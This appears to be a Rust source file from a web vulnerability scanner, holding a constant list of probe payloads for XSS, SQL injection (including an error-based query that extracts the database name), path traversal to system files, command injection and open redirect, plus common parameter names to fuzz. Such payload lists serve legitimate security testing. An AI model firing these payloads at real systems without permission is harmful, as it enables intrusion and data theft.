pub const LIST: &[&str] = &[
    // --- Cross-Site Scripting (XSS) ---
    "<script>alert(1)</script>",       // Basic tag injection
    "\"><img src=x onerror=alert(1)>", // Breaking out of an HTML attribute
    "javascript:alert(1)//",           // Testing for URI-based injection
    // --- SQL Injection (SQLi) ---
    "' OR '1'='1",     // Classic bypass
    "admin'--",        // Username comment-out
    "1' ORDER BY 1--", // Testing for column count
    "1' AND (SELECT 1 FROM (SELECT COUNT(*), CONCAT(0x7e, (SELECT DATABASE()), 0x7e, FLOOR(RAND(0)*2))x FROM INFORMATION_SCHEMA.PLUGINS GROUP BY x)a)--", // Error-based
    // --- Path Traversal / LFI ---
    "../../../../etc/passwd",           // Linux sensitive file
    "..\\..\\..\\..\\windows\\win.ini", // Windows sensitive file
    "/etc/hosts",                       // Basic file inclusion
    // --- Command Injection ---
    "; ls -la", // Unix command chaining
    "&& dir",   // Windows command chaining
    "| id",     // Pipe injection
    // --- Open Redirect ---
    "https://google.com", // Testing if the app redirects anywhere
];

pub const COMMON_PARAMS: &[&str] = &[
    "q", "id", "user", "page", "query", "search", "token", "file", "url", "redirect", "dest",
    "path", "dir",
];
